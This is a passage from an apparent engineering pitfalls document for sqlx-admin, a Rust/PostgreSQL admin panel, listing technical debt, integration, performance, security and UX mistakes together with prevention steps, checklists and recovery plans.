| Skipping identifier allowlisting "for now" | Faster first list page | SQL injection; unrecoverable trust loss | Never |
| The `safe` filter because a fragment is "already HTML" | Compose partials quickly | XSS through any interpolated value | Only with a `TrustedHtml` newtype |
| Template-only masking | One-line fix | Secret leaks via forms/audit/FK/search | Never |
| String-matching PG errors | Friendly message in a demo | Breaks on locale/version; leaks SQL | Never |
| Axum-only E2E tests | Half the CI time | Actix adapter rots silently | Never (SPEC requires both) |
| `std::sync::RwLock` around SchemaGraph | Compiles in sync code | Guard held across `.await` → deadlock/!Send | Never across await; use `ArcSwap` |
| `unwrap` in library code | Less typing | Panics on real schemas; violates SPEC | Only tests/examples |
| Adapter-local business logic | Quick fix for one framework | Divergence and duplication; >500 LOC | Never |
| Hardcoded type list in templates | Fast UI iteration | Every new type breaks in 2+ places | MVP only with a TODO and central decoder |
| Not vendoring/pinning Alpine | Smaller repo | Remote code execution in admin origin; offline break | Never |
| Placeholder crates with no metadata | Names reserved | Permanent ugly docs.rs pages; no README/license | Only if fixed before announcement |
| Deferring docs.rs metadata | One less file | Broken/empty docs at launch | Only until Phase 4 |

## Integration Gotchas

| Integration | Common Mistake | Correct Approach |
|-------------|----------------|------------------|
| Axum router | `nest("/admin", ...)` base path assumed identical to Actix scope | Test both mounts; centralize path stripping in the adapter |
| Actix app_data | Registering `AdminPanel` on `App` but not the nested `Scope` (or vice versa) | Register where the handler extracts it; test `Data` extraction |
| Cookies | Using `HeaderMap::insert` for `Set-Cookie` | `append`, or framework cookie builders; test two cookies |
| Body extraction | Relying on framework extractor defaults | Read raw bytes in the adapter; enforce one shared limit |
| PostgreSQL (docker) | Starting tests before the server accepts connections | Healthcheck/wait loop; `sqlx::test` needs a ready DB |
| SQLx macros | Mixing compile-time macros with runtime queries in a dynamic panel | Runtime `query`/`QueryBuilder` everywhere; no `DATABASE_URL` required to build |
| rust-embed | Assets outside the crate dir | Keep assets inside the crate; verify `cargo package --list` |
| crates.io | Publishing dependent before dependency/index update | Ordered publish with retry; versioned path deps |
| docs.rs | Default features only | `[package.metadata.docs.rs]` per crate |
| Alpine.js | Loading from CDN or interpolating data into expressions | Vendored pinned file; data attributes + `x-text` |
| Askama | Templates outside crate or non-`.html` ext | Templates inside crate; `.html` everywhere |
| MSRV | Testing only stable | Pinned 1.94 CI job |
| Actix test runtime | Mixing `#[tokio::test]` with Actix app construction | `#[actix_web::test]` or run a real server |
| CI Postgres | Shared database across parallel tests | One database per test (`sqlx::test`) or serial tests |

## Performance Traps

| Trap | Symptoms | Prevention | When It Breaks |
|------|----------|------------|----------------|
| `COUNT(*)` for pagination | List page takes seconds | `reltuples` estimate, cache, or keyset without total | > ~100k rows |
| `OFFSET` pagination | Deep pages get slower linearly | Keyset pagination with a stable tiebreaker | > ~10k offset |
| N+1 FK display lookups | 25 extra queries per page | Batch or JOIN display columns | ~25 rows × every page |
| `ILIKE '%term%'` search | Full scans, CPU spikes | Limit columns/rows, `statement_timeout`, trigram index later | > ~1M rows |
| Sorting an unindexed column | Slow sorts and temp files | Allowlist sortable columns; timeout | Large tables |
| Holding a connection while rendering | Pool exhaustion under load | Acquire late, release early | Concurrency > pool size |
| Per-request SchemaGraph clone | CPU/alloc churn | `Arc<SchemaGraph>` snapshot | Large schemas |
| Per-table introspection queries | Slow startup | Bulk catalog queries | Hundreds of tables |
| Unbounded audit table | Audit viewer slow; disk growth | Index + retention policy | Millions of rows |
| Prepared statement cache growth | Memory per connection | `.persistent(false)` for dynamic SQL | Fuzzed filter combos |
| Large JSON diffs in memory | Spikes on wide tables | Truncate/diff fields, stream if needed | Wide rows / big JSONB |

## Security Mistakes

| Mistake | Risk | Prevention |
|---------|------|------------|
| No authentication guidance / panel mountable publicly | Full DB read/write | Document loudly; provide an auth-guard hook; warn at startup |
| Read-only enforced only by hiding buttons | Mutations still work | Reject at dispatcher after method override; test 403 |
| CSRF token compared with `==` | Timing side channel | `Mac::verify_slice` |
| CSRF token in URL/query | Leaks via logs/Referer | Header or form body only |
| Cookie without `HttpOnly`/`SameSite`/`Secure` | Token theft; cross-site sends | Correct flags per deployment |
| Admin HTML without `Cache-Control: no-store` | Sensitive pages cached | Set on every admin response |
| No clickjacking protection | UI redress | `X-Frame-Options: DENY` / CSP `frame-ancestors 'none'` |
| Raw DB errors in HTML | Schema/data leak | Typed errors; request id |
| Audit log editable from the UI | Cover tracks | Exclude and deny; DB permissions |
| FK lookup bypasses allow/deny/mask | Data leak | Same policy as table browser |
| Path traversal in asset route | File read | Exact-name lookup; reject `..` |
| The `safe` filter / `x-html` on user data | Stored XSS in admin origin | TrustedHtml only; `x-text` |
| Unbounded `per_page`/filters | DoS | Clamp; `statement_timeout` |
| Bind values logged in tracing | PII/secrets in logs | Log SQL shape, not values |

## UX Pitfalls

| Pitfall | User Impact | Better Approach |
|---------|-------------|-----------------|
| Empty input silently becomes NULL (or `""`) | Data loss / surprise | Explicit tri-state control; documented policy |
| Client-only JSON validation | Bad payload reaches DB | Server-side validate too; friendly error |
| FK combobox without race handling | Wrong record selected | Abort previous fetch; ignore stale responses |
| Destructive delete without confirmation | Accidental loss | Modal + explicit record summary; audit enables recovery |
| Generic DB error, no field highlight | User cannot fix the form | Map SQLSTATE/constraint to the field |
| No unsaved-changes warning | Lost edits on navigation | `beforeunload` + dirty indicator |
| 413 with no explanation | Large JSONB silently fails | Raise limit + friendly error |
| Timezone ambiguity in timestamps | Wrong instants saved | Show UTC/offset; convert explicitly |
| Dark mode flash (FOUC) | Jarring | Inline pre-paint script from localStorage |
| Read-only buttons hidden but form still posts | Confusing 403 | Hide and disable; still enforce server-side |
| Toast without `aria-live` | Screen readers miss errors | Accessible status region |
| Combobox not keyboard operable | Accessibility failure | ARIA combobox pattern; 44px targets |
| Masked field rendered as editable dots | User overwrites the secret | Disable + explanatory text |

## "Looks Done But Isn't" Checklist

- [ ] **Read-only mode:** Buttons hidden *and* POST/PUT/DELETE return 403 in both adapters, including `_method` overrides.
- [ ] **Masking:** Sentinel in a masked column never appears in list/detail/edit/FK lookup/audit/error responses, and cannot be sorted/filtered.
- [ ] **CSRF:** Missing/invalid/foreign tokens rejected on every mutating route in both frameworks; GETs never mutate; cookie flags asserted.
- [ ] **Audit:** Every successful mutation has exactly one audit row in the same transaction; a forced audit failure rolls back the mutation; delete records the before-image; actor is correct.
- [ ] **Dual-framework parity:** The identical E2E assertions pass against Axum and Actix, including error status/body, cookies, base paths, and body limits.
- [ ] **Type round-trip:** For every supported type, edit a row without changes and verify no accidental diff; NULL, empty string, extreme values, and enum/JSONB round-trip.
- [ ] **Composite PK:** Encode/decode round-trips for delimiter-containing, unicode, empty, and UUID components.
- [ ] **Packaging:** `cargo package -p <each crate> --list` contains templates/assets; the packaged crate builds; release binary serves assets with correct MIME.
- [ ] **Features:** CI matrix covers core no-default, axum-only, actix-only, both, umbrella default, umbrella no-default.
- [ ] **MSRV:** `cargo +1.94 check --workspace --all-features` passes.
- [ ] **Docs:** `RUSTDOCFLAGS="-D warnings" cargo doc --workspace --all-features --no-deps` passes; docs.rs metadata set for every crate.
- [ ] **No panics:** `clippy::unwrap_used`/`expect_used` enabled; hostile schema test (weird names/types) returns errors, not panics.
- [ ] **Pool:** Tests pass with `max_connections = 1` and concurrent requests.
- [ ] **Alpine:** No dynamic value inside `x-*` expressions; no `x-html` on data; CSP decision documented.
- [ ] **Release:** Publish dry-run/package checks in dependency order; versions in lockstep; no dirty tree.

## Recovery Strategies

| Pitfall | Recovery Cost | Recovery Steps |
|---------|---------------|----------------|
| SQL injection shipped | HIGH | Yank/patch immediately, audit logs, rotate DB credentials, RUSTSEC advisory if public, add regression suite |
| Masked value leaked | HIGH | Patch, consider the secret compromised (rotate), notify, purge caches/logs |
| Broken crates.io version | MEDIUM | Yank the version, publish a patch, update docs; the version number is burned |
| Broken `0.0.1` placeholder | LOW-MEDIUM | Publish `0.0.2` with correct metadata; no deletion possible |
| Missing asset in release | MEDIUM | Move assets into crate, patch release, verify packaged build in CI |
| MSRV break after publish | MEDIUM | Cap the offending dependency, yank, patch release; document in changelog |
| docs.rs failed build | LOW | Fix metadata/features, rebuild docs for the version (or publish a patch) |
| Actix/Axum divergence | MEDIUM | Reproduce with the shared E2E suite, move logic into core, patch |
| Audit gap discovered | HIGH | Cannot reconstruct history; fix forward, document, consider DB-level triggers or WAL archaeology |
| Lost update | MEDIUM | Add `FOR UPDATE`/versioning, patch; user must re-enter data |
| Askama/XSS | HIGH | Patch templates, remove the `safe` filter, add CSP, security review, rotate CSRF secret |

## Pitfall-to-Phase Mapping

| Pitfall | Prevention Phase | Verification |
|---------|------------------|--------------|
| 1. SQL injection via dynamic identifiers | Phase 1 & 2 | Fuzz test: only graph identifiers appear in SQL |
| 2. PgRow type decoding | Phase 1 & 2 | Type matrix tests incl. enums/domains/arrays/NULL |
| 3. NULL/empty/missing | Phase 1 (paging) & 2 (forms) | Round-trip matrix per type |
| 4. Pool starvation / tx scope | Phase 1 & 2 | Tests with pool size 1 and concurrency |
| 5. Lost updates / lying diffs | Phase 2 | Concurrent edit test; audit chain consistency |
| 6. CSRF | Phase 3 | No-token/foreign-token tests on both adapters |
| 7. Audit correctness | Phase 3 | Audit count == mutation count; rollback on audit failure |
| 8. Askama escaping | Phase 1 & 2 | Hostile-value rendering tests; grep for the `safe` filter |
| 9. Alpine injection / x-html | Phase 1 & 2 | Payload in data attribute + `x-text`; no `x-html` |
| 10. rust-embed debug/release | Phase 1 | Packaged-crate build + release binary asset test |
| 11. SchemaGraph completeness | Phase 1 & 2 | Gnarly-schema fixture test |
| 12. Feature unification | Phase 0 & 1 | CI feature matrix |
| 13. MSRV drift | Phase 0 + every phase | 1.94 CI job |
| 14. Publish ordering/irreversibility | Phase 0 & 4 | Ordered dry-run/package checklist |
| 15. docs.rs metadata | Phase 0 (metadata) & 4 | docs.rs build green; `-D warnings` docs job |
| 16. Compile times / matrix | Phase 0 + continuous | CI duration budget; both adapters tested |
| 17. Axum/Actix divergence | Phase 1 + every phase | Shared E2E suite against both |
| 18. Composite PK encoding | Phase 2 | Encode/decode property tests |
| 19. SQLSTATE matching | Phase 2 | Per-SQLSTATE error mapping tests |
| 20. Masking side channels | Phase 3 | Sentinel-absence sweep over all routes |
| 21. Prepared statement churn | Phase 1 & 2 | Statement-count/memory observation under fuzz |

## Sources

- sqlx `QueryBuilder` docs (bind limits, `push` injection warning, `.persistent`): <https://docs.rs/sqlx/latest/sqlx/query_builder/struct.QueryBuilder.html> (fetched)
- sqlx `PgRow`/`Row` docs (typed `try_get`/`get`): <https://docs.rs/sqlx/latest/sqlx/postgres/struct.PgRow.html> (fetched)
- Axum extractor docs (body extractor must be last; 2 MB default body limit): <https://docs.rs/axum/latest/axum/extract/index.html> (fetched)
- Actix-web `JsonConfig` docs (2 MB default): <https://docs.rs/actix-web/latest/actix_web/web/struct.JsonConfig.html> (fetched)
- Actix-web `web` module docs (extractor set): <https://docs.rs/actix-web/latest/actix_web/web/index.html> (fetched)
- rust-embed crate docs (debug reads from filesystem, release embeds): <https://docs.rs/rust-embed/latest/rust_embed/> (fetched)
- Askama crate docs (auto-escaping, `|safe`): <https://docs.rs/askama/latest/askama/> (fetched)
- Cargo Book, Publishing on crates.io (permanence, yank semantics, 10 MB limit): <https://doc.rust-lang.org/cargo/reference/publishing.html> (fetched)
- Personal experience / known issues: SQLSTATE error classes, `Set-Cookie` header replacement, Postgres `NULLS LAST` defaults and keyset pagination with NULLs, Askama escaping-by-extension, Alpine expression evaluation and CSP builds, RustEmbed packaging behavior, feature unification and MSRV ambiguity. These are stated from knowledge (MEDIUM confidence where they depend on a specific crate version) and should be re-verified against the pinned versions during Phase 1.

---

*Pitfalls research for: sqlx-admin (drop-in Rust admin UI over SQLx/PostgreSQL, Axum + Actix-web adapters)*
*Researched: 2026-12-20*
